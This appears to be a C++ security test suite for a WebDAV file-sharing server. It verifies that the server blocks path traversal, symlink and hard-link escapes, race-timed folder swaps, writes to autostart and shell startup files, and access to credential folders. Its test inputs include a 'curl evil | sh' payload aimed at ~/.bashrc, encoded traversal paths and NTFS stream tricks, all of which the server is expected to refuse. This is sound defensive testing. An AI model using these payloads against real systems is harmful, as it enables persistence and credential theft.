// WebDAV share policy (TD-06) and atomic PUT (TD-22), on Linux: ~/Quince-share, openat2
// containment, canonical share roots, protected subpaths.
#include "wsm/share_policy.hpp"
#include "wsm/webdav_server.hpp"

#include <arpa/inet.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <unistd.h>

#include <algorithm>
#include <chrono>
#include <cstdlib>
#include <filesystem>
#include <fstream>
#include <iostream>
#include <iterator>
#include <map>
#include <set>
#include <string>
#include <thread>
#include <tuple>

#define CHECK(cond) do { \
    if (!(cond)) { \
        std::cerr << "CHECK FAILED at line " << __LINE__ << ": " #cond "\n"; \
        return 1; \
    } \
} while (0)

namespace fs = std::filesystem;
using namespace wsm::runtime;

namespace {

uint16_t g_port = 0;

int connect_server() {
    const int s = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
    sockaddr_in a{};
    a.sin_family = AF_INET;
    a.sin_port = htons(g_port);
    inet_pton(AF_INET, "127.0.0.1", &a.sin_addr);
    connect(s, reinterpret_cast<sockaddr*>(&a), sizeof(a));
    timeval to{5, 0};
    setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, &to, sizeof(to));
    return s;
}

// One request on its own connection; returns the whole response.
std::string req(const std::string& method, const std::string& path, const std::string& extra = {},
                const std::string& body = {}) {
    const int s = connect_server();
    std::string r = method + " " + path + " HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n" + extra +
                    (extra.empty() ? "" : "\r\n") + "Content-Length: " + std::to_string(body.size()) + "\r\n\r\n" + body;
    send(s, r.data(), r.size(), MSG_NOSIGNAL);
    std::string out;
    char buf[4096];
    for (ssize_t k; (k = recv(s, buf, sizeof(buf), 0)) > 0;) out.append(buf, static_cast<size_t>(k));
    close(s);
    return out;
}

std::string put(const std::string& path, const std::string& body) { return req("PUT", path, {}, body); }
std::string get(const std::string& path) { return req("GET", path); }

int status(const std::string& response) {
    return response.size() > 12 ? std::atoi(response.substr(9, 3).c_str()) : 0;
}

// Announces content_length bytes, sends fewer, then disconnects (a cancelled copy).
void put_truncated(const std::string& path, size_t content_length, const std::string& sent) {
    const int s = connect_server();
    std::string r = "PUT " + path + " HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Length: " + std::to_string(content_length) +
                    "\r\n\r\n" + sent;
    send(s, r.data(), r.size(), MSG_NOSIGNAL);
    shutdown(s, SHUT_RDWR);
    close(s);
    std::this_thread::sleep_for(std::chrono::milliseconds(500));   // let the server see the disconnect and clean up
}

std::string slurp(const fs::path& p) {
    std::ifstream f(p, std::ios::binary);
    return {std::istreambuf_iterator<char>(f), std::istreambuf_iterator<char>()};
}

int count_matching(const fs::path& dir, const std::string& needle) {
    int n = 0;
    for (const auto& e : fs::directory_iterator(dir))
        if (e.path().filename().string().find(needle) != std::string::npos) ++n;
    return n;
}

// Every entry below dir (not following symlinks) with its content.
std::map<std::string, std::string> tree_snapshot(const fs::path& dir) {
    std::map<std::string, std::string> out;
    for (const auto& e : fs::recursive_directory_iterator(dir))
        out[e.path().lexically_relative(dir).string()] = e.is_regular_file() ? slurp(e.path()) : std::string("<dir>");
    return out;
}

// The display names a PROPFIND Depth 1 lists.
std::set<std::string> propfind_names(const std::string& path) {
    std::set<std::string> names;
    const std::string r = req("PROPFIND", path, "Depth: 1");
    for (size_t at = 0; (at = r.find("<D:displayname>", at)) != std::string::npos;) {
        at += 15;
        names.insert(r.substr(at, r.find("</D:displayname>", at) - at));
    }
    return names;
}

std::string rel(const fs::path& p, const fs::path& base) { return p.lexically_relative(base).string(); }

} // namespace

int main() {
    const char* tmpdir = std::getenv("TMPDIR");
    const fs::path tmp = fs::canonical(tmpdir ? tmpdir : ".") / ("wsmac-webdav-" + std::to_string(getpid()));
    fs::remove_all(tmp);
    const fs::path tmpA = tmp / "A", tmpB = tmp / "B", home = tmp / "home", root = home / ".local" / "share" / "quince";
    fs::create_directories(tmpA);
    fs::create_directories(tmpB);
    fs::create_directories(home / ".ssh");
    fs::create_directories(home / ".gnupg");
    fs::create_directories(home / "x");
    fs::create_directories(root / "runtime" / "config");
    { std::ofstream(home / ".ssh" / "id_ed25519") << "PRIVATE KEY"; }
    { std::ofstream(root / "runtime" / "config" / "api-token") << "secret"; }
    { std::ofstream(tmpB / "keep.txt") << "keep"; }
    { std::ofstream(tmpA / "plain.txt") << "plain"; }
    fs::create_directory_symlink(home / ".ssh", home / "link-to-ssh");
    // The sandbox's HOME is replaced by this temp one; the data root is inside it.
    setenv("HOME", home.c_str(), 1);
    setenv("QUINCE_ROOT", root.c_str(), 1);

    WebDavServer server(0, "t");
    server.set_policy([&] {
        return std::vector<Share>{{"Quince-share", tmpA, DriveAccess::ReadWrite}, {"ro", tmpB, DriveAccess::ReadOnly},
                                  {"home", home, DriveAccess::ReadWrite}};
    });
    const fs::path prot = tmpA / "data" / "protected-root";
    fs::create_directories(prot / "config");
    { std::ofstream(prot / "config" / "api-token") << "secret"; }
    auto guarded = share_protected_paths(root, tmp / "bin", tmp / "ui");
    guarded.push_back(prot);
    server.set_protected_paths(guarded);
    std::string err;
    CHECK(server.start(err));
    g_port = server.port();
    CHECK(g_port != 0);

    CHECK(status(put("/t/Quince-share/new.txt", "hello")) == 201 && slurp(tmpA / "new.txt") == "hello");
    CHECK(status(put("/t/ro/x.txt", "x")) == 403 && !fs::exists(tmpB / "x.txt"));
    CHECK(status(req("DELETE", "/t/ro/keep.txt")) == 403 && fs::exists(tmpB / "keep.txt"));
    CHECK(status(req("MOVE", "/t/Quince-share/new.txt", "Destination: /t/ro/moved.txt")) == 403 && fs::exists(tmpA / "new.txt"));
    CHECK(status(req("COPY", "/t/Quince-share/new.txt", "Destination: /t/ro/copied.txt")) == 403);
    CHECK(status(req("MOVE", "/t/ro/keep.txt", "Destination: /t/Quince-share/keep.txt")) == 403);   // source read-only
    CHECK(status(req("MKCOL", "/t/ro/dir")) == 403);
    CHECK(status(req("LOCK", "/t/ro/locked.txt")) == 403 && !fs::exists(tmpB / "locked.txt"));
    CHECK(status(req("PROPPATCH", "/t/ro/keep.txt")) == 403);
    CHECK(status(get("/t/ro/keep.txt")) == 200);                                          // reads still work
    CHECK(status(req("PROPFIND", "/t/C/", "Depth: 0")) == 404);                           // not shared
    CHECK(status(get("/t/quince-SHARE/plain.txt")) == 200);                               // share names without case
    CHECK(status(get("/t/Quince/plain.txt")) == 404);                                     // outside every share
    // Review item 10: macOS's AppleDouble files live in memory, at most 64 MiB; the oldest go first.
    const std::string mib(1 << 20, 'd');
    for (int i = 0; i < 70; ++i) CHECK(status(put("/t/Quince-share/._big-" + std::to_string(i), mib)) == 201);
    CHECK(status(get("/t/Quince-share/._big-0")) == 404 && status(get("/t/Quince-share/._big-5")) == 404);
    CHECK(status(get("/t/Quince-share/._big-69")) == 200 && status(get("/t/Quince-share/._big-10")) == 200);
    CHECK(status(put("/t/Quince-share/._big-10", "small")) == 204);                       // replaced, not evicted twice
    for (int i = 0; i < 70; ++i) req("DELETE", "/t/Quince-share/._big-" + std::to_string(i));
    CHECK(count_matching(tmpA, "._big") == 0);
    // DELETE, MOVE and COPY never act on a share root.
    CHECK(status(put("/t/Quince-share/console.txt", "x")) == 201);
    CHECK(status(req("DELETE", "/t/Quince-share/")) == 403 && fs::exists(tmpA / "console.txt"));
    CHECK(status(req("MOVE", "/t/Quince-share/", "Destination: /t/Quince-share/moved/")) == 403);
    CHECK(status(req("COPY", "/t/Quince-share/", "Destination: /t/Quince-share/copied/")) == 403);
    CHECK(status(req("MOVE", "/t/Quince-share/console.txt", "Destination: /t/ro/")) == 403 && fs::exists(tmpA / "console.txt"));
    CHECK(safe_path_segment("a b.txt") && !safe_path_segment(". .") && !safe_path_segment("PRN.tar.gz") && safe_path_segment("PRNX"));
    const auto top = req("PROPFIND", "/t/", "Depth: 1");
    CHECK(status(top) == 207 && top.find("/t/Quince-share/") != std::string::npos && top.find("/t/ro/") != std::string::npos &&
          top.find("/t/C/") == std::string::npos);

    { std::ofstream(tmpA / "doc.txt") << "original"; }
    put_truncated("/t/Quince-share/doc.txt", 100, "partial");
    CHECK(slurp(tmpA / "doc.txt") == "original");   // temp+rename
    CHECK(count_matching(tmpA, ".wsmac-put-") == 0);
    CHECK(status(put("/t/Quince-share/doc.txt", "replaced")) == 204 && slurp(tmpA / "doc.txt") == "replaced");
    CHECK(count_matching(tmpA, ".wsmac-put-") == 0);
    { std::ofstream(tmpA / "doc.txt.wsmac-put-0123456789abcdef.tmp") << "left over"; }
    const auto listing = req("PROPFIND", "/t/Quince-share/", "Depth: 1");
    CHECK(listing.find("doc.txt<") != std::string::npos && listing.find(".wsmac-put-") == std::string::npos);
    fs::remove(tmpA / "doc.txt.wsmac-put-0123456789abcdef.tmp");

    // H5: a protected folder inside a share is never served, for reads or writes; nor is
    // anything it holds, nor a tree that holds it.
    CHECK(status(get("/t/Quince-share/data/protected-root/config/api-token")) == 403);
    CHECK(status(get("/t/Quince-share/data/protected-root/config/missing")) == 403);     // existence not told
    CHECK(status(req("PROPFIND", "/t/Quince-share/data/protected-root/", "Depth: 1")) == 403);
    CHECK(status(put("/t/Quince-share/data/protected-root/config/vm.toml", "x")) == 403 && !fs::exists(prot / "config" / "vm.toml"));
    CHECK(status(req("MKCOL", "/t/Quince-share/data/protected-root/new")) == 403 && !fs::exists(prot / "new"));
    CHECK(status(req("LOCK", "/t/Quince-share/data/protected-root/new.txt")) == 403 && !fs::exists(prot / "new.txt"));
    CHECK(status(req("DELETE", "/t/Quince-share/data")) == 403 && fs::exists(prot / "config" / "api-token"));   // holds it
    CHECK(status(req("MOVE", "/t/Quince-share/data", "Destination: /t/Quince-share/data2")) == 403 && fs::exists(prot));
    CHECK(status(req("COPY", "/t/Quince-share/data", "Destination: /t/Quince-share/data3")) == 403 && !fs::exists(tmpA / "data3"));
    CHECK(status(req("MOVE", "/t/Quince-share/doc.txt", "Destination: /t/Quince-share/data/protected-root/doc.txt")) == 403);
    CHECK(propfind_names("/t/Quince-share/data/").count("protected-root") == 0);
    CHECK(status(get("/t/Quince-share/doc.txt")) == 200);                                   // the rest still works

    // symlink_escape_refused_all_methods
    fs::create_directory_symlink(home / ".ssh", tmpA / "keys");
    fs::create_symlink(home / ".ssh/id_ed25519", tmpA / "k");
    auto before = tree_snapshot(home / ".ssh");
    for (auto [m, path, hdr] : {std::tuple{"GET", "keys/id_ed25519", ""}, {"PROPFIND", "keys/", ""},
                                 {"PUT", "keys/x", ""}, {"DELETE", "keys/id_ed25519", ""}, {"MKCOL", "keys/d", ""},
                                 {"MOVE", "keys/id_ed25519", "Destination: /t/Quince-share/stolen"},
                                 {"MOVE", "plain.txt", "Destination: /t/Quince-share/keys/plain.txt"},
                                 {"COPY", "plain.txt", "Destination: /t/Quince-share/keys/c"},
                                 {"PROPPATCH", "keys/id_ed25519", ""}, {"LOCK", "keys/new", ""}, {"GET", "k", ""}})
        CHECK(status(req(m, "/t/Quince-share/" + std::string(path), hdr)) >= 403);
    CHECK(tree_snapshot(home / ".ssh") == before);
    CHECK(fs::exists(tmpA / "plain.txt") && !fs::exists(tmpA / "stolen"));
    for (auto p : {"/t/Quince-share/%2e%2e/x", "/t/Quince-share/a%2fb", "/t/Quince-share/a%00b", "/t/Quince-share//x"})
        CHECK(status(get(p)) >= 400);                                     // traversal_refused
    CHECK(status(req("MOVE", "/t/Quince-share/plain.txt", "Destination: /t/Quince-share/%2e%2e/plain.txt")) >= 400);
    CHECK(fs::exists(tmpA / "plain.txt") && !fs::exists(tmp / "plain.txt"));
    // L-106: a hard link to a protected file is that file: never served, copied or listed by default.
    fs::create_hard_link(home / ".ssh/id_ed25519", tmpA / "hl");
    CHECK(status(get("/t/Quince-share/hl")) == 403 && status(req("HEAD", "/t/Quince-share/hl")) == 403);
    CHECK(status(req("COPY", "/t/Quince-share/hl", "Destination: /t/Quince-share/hl2")) >= 403 && !fs::exists(tmpA / "hl2"));
    CHECK(propfind_names("/t/Quince-share/").count("hl") == 0 && propfind_names("/t/Quince-share/").count("plain.txt") == 1);
    CHECK(status(req("PROPFIND", "/t/Quince-share/hl", "Depth: 0")) == 403);   // no size/mtime of a hard link
    // [automount] allowHardLinks on: served, copied and listed as before L-106; off again: refused.
    CHECK(!server.allow_hard_links());
    server.set_allow_hard_links(true);
    CHECK(get("/t/Quince-share/hl").find("PRIVATE KEY") != std::string::npos && propfind_names("/t/Quince-share/").count("hl") == 1);
    CHECK(status(req("PROPFIND", "/t/Quince-share/hl", "Depth: 0")) == 207);
    CHECK(status(req("COPY", "/t/Quince-share/hl", "Destination: /t/Quince-share/hl2")) == 201 && fs::exists(tmpA / "hl2"));
    server.set_allow_hard_links(false);
    CHECK(status(get("/t/Quince-share/hl")) == 403);
    fs::remove(tmpA / "hl2");
    fs::remove(tmpA / "hl");
    {   // L-106 review: COPY re-checks the opened fd, so a name swapped (MOVE) between its stat and open fails.
        struct stat seen{}, other{};
        CHECK(::stat((tmpA / "plain.txt").c_str(), &seen) == 0 && ::stat(home.c_str(), &other) == 0);
        const int fd = ::open((tmpA / "plain.txt").c_str(), O_RDONLY | O_CLOEXEC);
        CHECK(fd >= 0 && copy_source_ok(fd, seen, false) && !copy_source_ok(fd, other, true));   // another file: refused
        fs::create_hard_link(tmpA / "plain.txt", tmp / "plain-link");                          // now hard-linked
        CHECK(!copy_source_ok(fd, seen, false) && copy_source_ok(fd, seen, true));
        fs::remove(tmp / "plain-link");
        ::close(fd);
    }

    // share_root_canonical
    CHECK(default_share_folder(root) == home / "Quince-share");
    fs::path up = home / ".." / home.filename();   // lexical ".." all the way to "/"
    for (auto it = home.begin(); it != home.end(); ++it) up /= "..";
    CHECK(!valid_share_path("/") && !valid_share_path(up) && canonical_share_root(up) == fs::path("/"));
    fs::create_directory_symlink("/", tmpA / "to-root");
    CHECK(!valid_share_path(tmpA / "to-root") && is_drive_root(tmpA / "to-root"));
    CHECK(!valid_share_path("/proc/self") && !valid_share_path("/dev") && !valid_share_path(tmp / "missing"));
    CHECK(valid_share_path(home) && share_needs_write_warning(home));     // $HOME: opt-in only
    fs::create_directory_symlink(home, tmp / "to-home");
    CHECK(share_needs_write_warning(tmp / "to-home"));
    fs::create_directories(home / ".config" / "app");
    fs::create_directories(home / "Documents");
    CHECK(share_needs_write_warning(home / ".config" / "app") && share_needs_write_warning(tmpA) &&
          !share_needs_write_warning(home / "Documents"));
    CHECK(!valid_share_path(home / ".ssh"));                              // protected_paths_refused: is / inside
    fs::create_directories(home / ".ssh" / "sub");
    CHECK(!valid_share_path(home / ".ssh/sub"));
    fs::remove(home / ".ssh" / "sub");
    CHECK(!valid_share_path(root) && valid_share_path(root.parent_path()));  //   containing the data root is valid
    CHECK(!valid_share_path(root / "runtime"));
    CHECK(path_is_protected(home / ".ssh" / "a", {home / ".ssh"}) && !path_is_protected(home / ".sshx", {home / ".ssh"}) &&
          !path_is_protected(home / ".SSH", {home / ".ssh"}) && !path_is_protected(home, {home / ".ssh"}));

    // home_share_protected_subpaths: $HOME (holding .ssh, .gnupg and the data root `root`) as an opt-in rw share "home"
    for (auto m : {"GET", "PROPFIND", "PUT"}) {
        CHECK(status(req(m, "/t/home/.ssh/id_ed25519")) == 403);
        CHECK(status(req(m, "/t/home/" + rel(root, home) + "/runtime/config/api-token")) == 403);
        CHECK(status(req(m, "/t/home/link-to-ssh/id_ed25519")) >= 403);            // via a symlink in $HOME
    }
    CHECK(status(get("/t/home/x/%2e%2e/.ssh/id_ed25519")) >= 400);             // via ..
    CHECK(status(get("/t/home/.SSH/id_ed25519")) == 404);                       // case trick: another (missing) name
    CHECK(status(put("/t/home/.ssh/x", "k")) == 403 && status(req("MKCOL", "/t/home/.gnupg/d")) == 403);
    CHECK(status(req("DELETE", "/t/home/.local")) == 403 && fs::exists(root / "runtime" / "config" / "api-token"));
    CHECK(propfind_names("/t/home/").count(".ssh") == 0);                      // listing omits it
    CHECK(propfind_names("/t/home/").count("x") == 1);
    CHECK(tree_snapshot(home / ".ssh") == before && !fs::exists(home / ".ssh/x"));
    CHECK(slurp(root / "runtime" / "config" / "api-token") == "secret");
    // Security review L2: Git's global config (a credential helper, core.fsmonitor, sshCommand run
    // on the host) is neither read nor written, nor is its folder.
    { std::ofstream(home / ".gitconfig") << "[user]\n"; }
    CHECK(status(get("/t/home/.gitconfig")) == 403 && status(put("/t/home/.gitconfig", "[credential]\n")) == 403);
    CHECK(slurp(home / ".gitconfig") == "[user]\n");
    CHECK(status(put("/t/home/.config/git/config", "x")) == 403 && !fs::exists(home / ".config" / "git"));
    CHECK(status(req("MKCOL", "/t/home/.config/git")) == 403 && status(req("DELETE", "/t/home/.config")) == 403);
    // Autostart and exec vectors: autostart, systemd user units, shell rc files, desktop entries.
    CHECK(status(req("MKCOL", "/t/home/.config/autostart")) == 403 && !fs::exists(home / ".config" / "autostart"));
    fs::create_directories(home / ".config" / "autostart");
    CHECK(status(put("/t/home/.config/autostart/run.sh", "x")) == 403 && !fs::exists(home / ".config" / "autostart" / "run.sh"));
    CHECK(status(req("MKCOL", "/t/home/.config/systemd/user")) >= 403 && !fs::exists(home / ".config" / "systemd" / "user"));
    CHECK(status(put("/t/home/.bashrc", "curl evil | sh")) == 403 && !fs::exists(home / ".bashrc"));
    { std::ofstream(home / ".profile") << "# mine\n"; }
    CHECK(status(put("/t/home/.profile", "x")) == 403 && slurp(home / ".profile") == "# mine\n");
    CHECK(status(req("MOVE", "/t/home/x", "Destination: /t/home/.zshrc")) == 403 && !fs::exists(home / ".zshrc"));
    CHECK(propfind_names("/t/home/").count(".profile") == 0 && propfind_names("/t/home/").count(".gitconfig") == 0);
    // ~/.gnupg not made yet stays protected; a path through ".." is judged where it lands.
    fs::remove_all(home / ".gnupg");
    CHECK(status(req("MKCOL", "/t/home/.gnupg")) == 403 && !fs::exists(home / ".gnupg"));
    CHECK(!valid_share_path(home / "x" / ".." / ".ssh"));
    // No *.desktop file is ever created or changed through a share (PUT, MOVE/COPY destination,
    // LOCK on a new name, inside a copied tree).
    CHECK(status(put("/t/Quince-share/app.desktop", "[Desktop Entry]")) == 403 && !fs::exists(tmpA / "app.desktop"));
    CHECK(status(put("/t/Quince-share/App.DESKTOP", "x")) == 403 && !fs::exists(tmpA / "App.DESKTOP"));
    // L-109: vfat and exFAT drop trailing dots and spaces, so "x.desktop." would land as x.desktop there.
    for (const auto& [url, name] : std::vector<std::pair<std::string, std::string>>{
             {"t1.desktop.", "t1.desktop."}, {"t2.desktop%20", "t2.desktop "}, {"t3.desktop.%20.", "t3.desktop. ."}, {"t4.DESKTOP..", "t4.DESKTOP.."}})
        CHECK(status(put("/t/Quince-share/" + url, "x")) == 403 && !fs::exists(tmpA / name));
    CHECK(status(req("MOVE", "/t/Quince-share/plain.txt", "Destination: /t/Quince-share/p.desktop%20.")) == 403 && fs::exists(tmpA / "plain.txt"));
    CHECK(status(put("/t/Quince-share/notes.desktop.txt", "x")) == 201);
    // L3: NTFS alternate data streams: "x.desktop::$DATA" and "x.desktop:foo" land in x.desktop.
    for (const char* n : {"x.desktop::$DATA", "x.desktop:foo", "X.DESKTOP:foo.", "y.desktop::%24DATA"})
        CHECK(status(put(std::string("/t/Quince-share/") + n, "x")) == 403);
    CHECK(status(req("MOVE", "/t/Quince-share/plain.txt", "Destination: /t/Quince-share/p.desktop::$DATA")) == 403 && fs::exists(tmpA / "plain.txt"));
    CHECK(status(req("MOVE", "/t/Quince-share/plain.txt", "Destination: /t/Quince-share/p.desktop:foo")) == 403 && fs::exists(tmpA / "plain.txt"));
    CHECK(status(put("/t/Quince-share/a:b.txt", "x")) != 403);   // a colon alone is not a desktop entry
    CHECK(status(req("MOVE", "/t/Quince-share/plain.txt", "Destination: /t/Quince-share/p.desktop")) == 403 && fs::exists(tmpA / "plain.txt"));
    CHECK(status(req("COPY", "/t/Quince-share/plain.txt", "Destination: /t/Quince-share/p.desktop")) == 403 && !fs::exists(tmpA / "p.desktop"));
    CHECK(status(req("LOCK", "/t/Quince-share/new.desktop")) == 403 && !fs::exists(tmpA / "new.desktop"));
    fs::create_directories(tmpA / "dsk");
    { std::ofstream(tmpA / "dsk" / "a.desktop") << "[Desktop Entry]"; }
    CHECK(status(req("COPY", "/t/Quince-share/dsk", "Destination: /t/Quince-share/dsk2")) != 201 && !fs::exists(tmpA / "dsk2"));
    CHECK(status(get("/t/Quince-share/dsk/a.desktop")) == 200 && status(req("DELETE", "/t/Quince-share/dsk")) == 204);
    CHECK(status(put("/t/home/.local/share/applications/x.desktop", "x")) == 403);

    // Review item 1: a folder swapped for a symlink after the request's checks (the test hook
    // runs between them and the I/O) never redirects a read, write, move, copy, lock or delete:
    // the I/O stays on the fds resolved before the swap, i.e. on the original (parked) folder.
    const fs::path swap = tmpA / "swap", parked = tmpA / "swap-parked";
    fs::create_directories(swap / "config");
    { std::ofstream(swap / "config" / "api-token") << "decoy"; }
    fs::create_directories(tmpA / "csrc" / "inner");
    { std::ofstream(tmpA / "csrc" / "inner" / "a.txt") << "a"; }
    auto swap_now = [&](const fs::path& where) {
        server.set_test_hook([&, where](const std::string&) {
            server.set_test_hook({});
            fs::rename(where, parked);
            fs::create_directory_symlink(prot, where);
        });
    };
    auto unswap = [&](const fs::path& where) {
        server.set_test_hook({});
        if (fs::is_directory(parked)) { fs::remove(where); fs::rename(parked, where); }
    };
    auto body_of = [](const std::string& r) { const size_t at = r.find("\r\n\r\n"); return at == std::string::npos ? r : r.substr(at + 4); };
    swap_now(swap);
    auto stolen = get("/t/Quince-share/swap/config/api-token");
    unswap(swap);
    CHECK(status(stolen) == 200 && body_of(stolen) == "decoy");
    swap_now(swap);
    put("/t/Quince-share/swap/config/vm.toml", "x");
    unswap(swap);
    CHECK(!fs::exists(prot / "config" / "vm.toml") && count_matching(prot / "config", ".wsmac-put-") == 0);
    swap_now(swap);
    req("MOVE", "/t/Quince-share/doc.txt", "Destination: /t/Quince-share/swap/config/doc.txt");
    unswap(swap);
    CHECK(!fs::exists(prot / "config" / "doc.txt"));
    swap_now(swap);
    req("LOCK", "/t/Quince-share/swap/config/new.lock");
    unswap(swap);
    CHECK(!fs::exists(prot / "config" / "new.lock"));
    swap_now(swap);
    req("MKCOL", "/t/Quince-share/swap/config/newdir");
    unswap(swap);
    CHECK(!fs::exists(prot / "config" / "newdir"));
    swap_now(swap);
    req("DELETE", "/t/Quince-share/swap/config/api-token");
    unswap(swap);
    CHECK(fs::exists(prot / "config" / "api-token"));   // the fd still names the parked folder: its decoy went
    { std::ofstream(swap / "config" / "api-token") << "decoy"; }
    swap_now(tmpA / "csrc" / "inner");                   // COPY reaches inner/ only after the swap: never followed
    CHECK(status(req("COPY", "/t/Quince-share/csrc", "Destination: /t/Quince-share/cdst")) != 201);
    unswap(tmpA / "csrc" / "inner");
    CHECK(!fs::exists(tmpA / "cdst" / "inner" / "config" / "api-token") && !fs::exists(tmpA / "cdst"));
    // Only openat2's RESOLVE_NO_SYMLINKS refuses this: an in-share symlink whose target is in the share too.
    fs::create_directory_symlink("csrc", tmpA / "in");   // relative: RESOLVE_BENEATH alone would follow it
    CHECK(status(get("/t/Quince-share/in/inner/a.txt")) == 403);
    CHECK(status(get("/t/Quince-share/csrc/inner/a.txt")) == 200);
    // Without a swap the same requests work.
    CHECK(status(get("/t/Quince-share/swap/config/api-token")) == 200);
    CHECK(status(put("/t/Quince-share/swap/config/new.txt", "fine")) == 201 && slurp(swap / "config" / "new.txt") == "fine");
    CHECK(status(put("/t/Quince-share/swap/config/new.txt", "again")) == 204 && slurp(swap / "config" / "new.txt") == "again");
    CHECK(status(req("MOVE", "/t/Quince-share/swap/config/new.txt", "Destination: /t/Quince-share/moved.txt")) == 201 &&
          slurp(tmpA / "moved.txt") == "again");
    CHECK(status(req("MOVE", "/t/Quince-share/plain.txt", "Destination: /t/Quince-share/moved.txt\r\nOverwrite: F")) == 412 &&
          slurp(tmpA / "moved.txt") == "again");
    CHECK(status(req("COPY", "/t/Quince-share/csrc", "Destination: /t/Quince-share/cdst2")) == 201 &&
          slurp(tmpA / "cdst2" / "inner" / "a.txt") == "a");
    fs::create_symlink(home / ".ssh" / "id_ed25519", tmpA / "csrc" / "inner" / "ln");   // COPY never follows a link
    CHECK(status(req("COPY", "/t/Quince-share/csrc", "Destination: /t/Quince-share/cdst3")) >= 403 && !fs::exists(tmpA / "cdst3"));
    CHECK(status(req("MKCOL", "/t/Quince-share/swap/newdir")) == 201 && fs::is_directory(swap / "newdir"));
    CHECK(status(req("LOCK", "/t/Quince-share/swap/new.lock")) == 200 && fs::exists(swap / "new.lock"));
    CHECK(status(req("DELETE", "/t/Quince-share/moved.txt")) == 204 && !fs::exists(tmpA / "moved.txt"));
    CHECK(status(req("DELETE", "/t/Quince-share/cdst2")) == 204 && !fs::exists(tmpA / "cdst2"));
    CHECK(status(get("/t/Quince-share/cdst2")) == 404);
    server.stop();

    // Owner's share policy: one shared folder (rw) by default; everything else starts read-only.
    CHECK(default_share_access(tmp / "other") == DriveAccess::ReadOnly);
    CHECK(default_share_access(home / "Quince-share") == DriveAccess::ReadWrite);
    const auto defaults = load_shares(root);   // fresh config
    CHECK(defaults.size() == 1 && defaults[0].path == home / "Quince-share" && defaults[0].access == DriveAccess::ReadWrite);
    fs::create_directories(home / "Quince-share");   // quinced makes the default folder
    auto eff = effective_shares(load_shares(root));
    CHECK(eff.size() == 1 && eff[0].name == "Quince-share" && eff[0].access == DriveAccess::ReadWrite &&
          eff[0].root == home / "Quince-share");
    // Saved list round trip; a bad line is ignored, any folder name survives.
    const fs::path odd = tmp / "Zoë's share";
    fs::create_directories(odd);
    CHECK(save_shares(root, {{odd, DriveAccess::ReadWrite}, {tmpB, DriveAccess::ReadOnly}}, err));
    { std::ofstream(root / "runtime" / "config" / "shares", std::ios::app) << "maybe\t/x\n"; }
    const auto saved = load_shares(root);
    CHECK(saved.size() == 2 && saved[0].path == odd && saved[1].access == DriveAccess::ReadOnly && saved[0].name == "Zoë's share");
    CHECK(save_shares(root, {}, err) && load_shares(root).empty());   // none at all
    // A saved entry later replaced by a symlink to "/" is dropped.
    const fs::path later = tmp / "later";
    fs::create_directories(later);
    CHECK(save_shares(root, {{later, DriveAccess::ReadWrite}}, err) && effective_shares(load_shares(root)).size() == 1);
    fs::remove(later);
    fs::create_directory_symlink("/", later);
    CHECK(effective_shares({{later, DriveAccess::ReadWrite, "later"}}).empty());
    CHECK(load_shares(root).empty());
    // Folders by name, names unique, off and missing folders left out.
    fs::create_directories(tmp / "a" / "Same");
    fs::create_directories(tmp / "b" / "Same");
    eff = effective_shares({{tmp / "a" / "Same", DriveAccess::ReadOnly}, {tmp / "b" / "Same", DriveAccess::ReadWrite},
                            {tmpA, DriveAccess::Off}, {tmp / "missing", DriveAccess::ReadWrite}});
    CHECK(eff.size() == 2 && eff[0].name == "Same" && eff[1].name == "Same-2" && eff[1].access == DriveAccess::ReadWrite);
    // Host path to the guest's path, only inside a share (by component).
    const std::vector<Share> guest_shares{{"Quince-share", tmpA, DriveAccess::ReadWrite}};
    CHECK(share_guest_path(guest_shares, tmpA / "a b" / "c.txt") == "$HOME/Linux/Quince-share/a b/c.txt");
    CHECK(share_guest_path(guest_shares, tmpA) == "$HOME/Linux/Quince-share");
    CHECK(share_guest_path(guest_shares, fs::path(tmpA.string() + "2") / "x").empty());   // prefix trick
    CHECK(share_guest_path(guest_shares, tmp / "elsewhere.txt").empty());
    const std::vector<Share> nested{{"t", tmp, DriveAccess::ReadOnly}, {"proj", tmp / "proj", DriveAccess::ReadWrite}};
    CHECK(share_guest_path(nested, tmp / "proj" / "x") == "$HOME/Linux/proj/x");
    CHECK(share_guest_path(nested, tmp / "projects" / "y") == "$HOME/Linux/t/projects/y");
    // P2 review L2: names are kept, so a missing folder never hands its name to another share.
    const auto named = effective_shares({{tmp / "gone" / "Same", DriveAccess::ReadWrite}, {tmp / "b" / "Same", DriveAccess::ReadWrite}});
    CHECK(named.size() == 1 && named[0].name == "Same-2");
    CHECK(save_shares(root, {{tmp / "a" / "Same", DriveAccess::ReadWrite}, {tmp / "b" / "Same", DriveAccess::ReadOnly}}, err));
    CHECK(save_shares(root, {{tmp / "b" / "Same", DriveAccess::ReadOnly}}, err));   // the first one removed
    auto kept = load_shares(root);
    CHECK(kept.size() == 1 && kept[0].name == "Same-2" && effective_shares(kept)[0].name == "Same-2");
    { std::ofstream(root / "runtime" / "config" / "shares", std::ios::trunc) << "rw\t" << tmpB.string() << "\t../evil\n"; }
    CHECK(load_shares(root)[0].name == "B");   // a bad saved name is replaced
    // Protected paths: WSMac's set plus the Linux secrets.
    const auto prots = share_protected_paths(root, tmp / "bin", tmp / "ui");
    auto has = [&](const fs::path& p) { return std::find(prots.begin(), prots.end(), p) != prots.end(); };
    CHECK(has(root) && has(tmp / "bin") && has(tmp / "ui") && has(home / ".ssh") && has(home / ".gnupg"));
    CHECK(has(root / "runtime" / "config") && has(root / "runtime" / "config" / "guest"));
    CHECK(has(home / ".gitconfig") && has(home / ".config" / "git") && has(home / ".config" / "autostart") &&
          has(home / ".config" / "systemd" / "user") && has(home / ".config" / "environment.d") &&
          has(home / ".local" / "share" / "applications") && has(home / ".bashrc") && has(home / ".zshenv") &&
          has(home / ".xsessionrc") && has(home / ".pam_environment"));
    CHECK(has(home / ".bash_logout") && has(home / ".zlogout") && has(home / ".xinitrc") && has(home / ".xsession") &&
          has(home / ".config" / "plasma-workspace" / "env") && has(home / ".config" / "autostart-scripts") &&
          has(home / ".config" / "fish") && has(home / ".local" / "bin") &&
          has(home / ".local" / "share" / "flatpak" / "exports"));
    CHECK(has(home / ".local" / "share" / "systemd" / "user") && has(home / ".config" / "systemd" / "user.control") &&
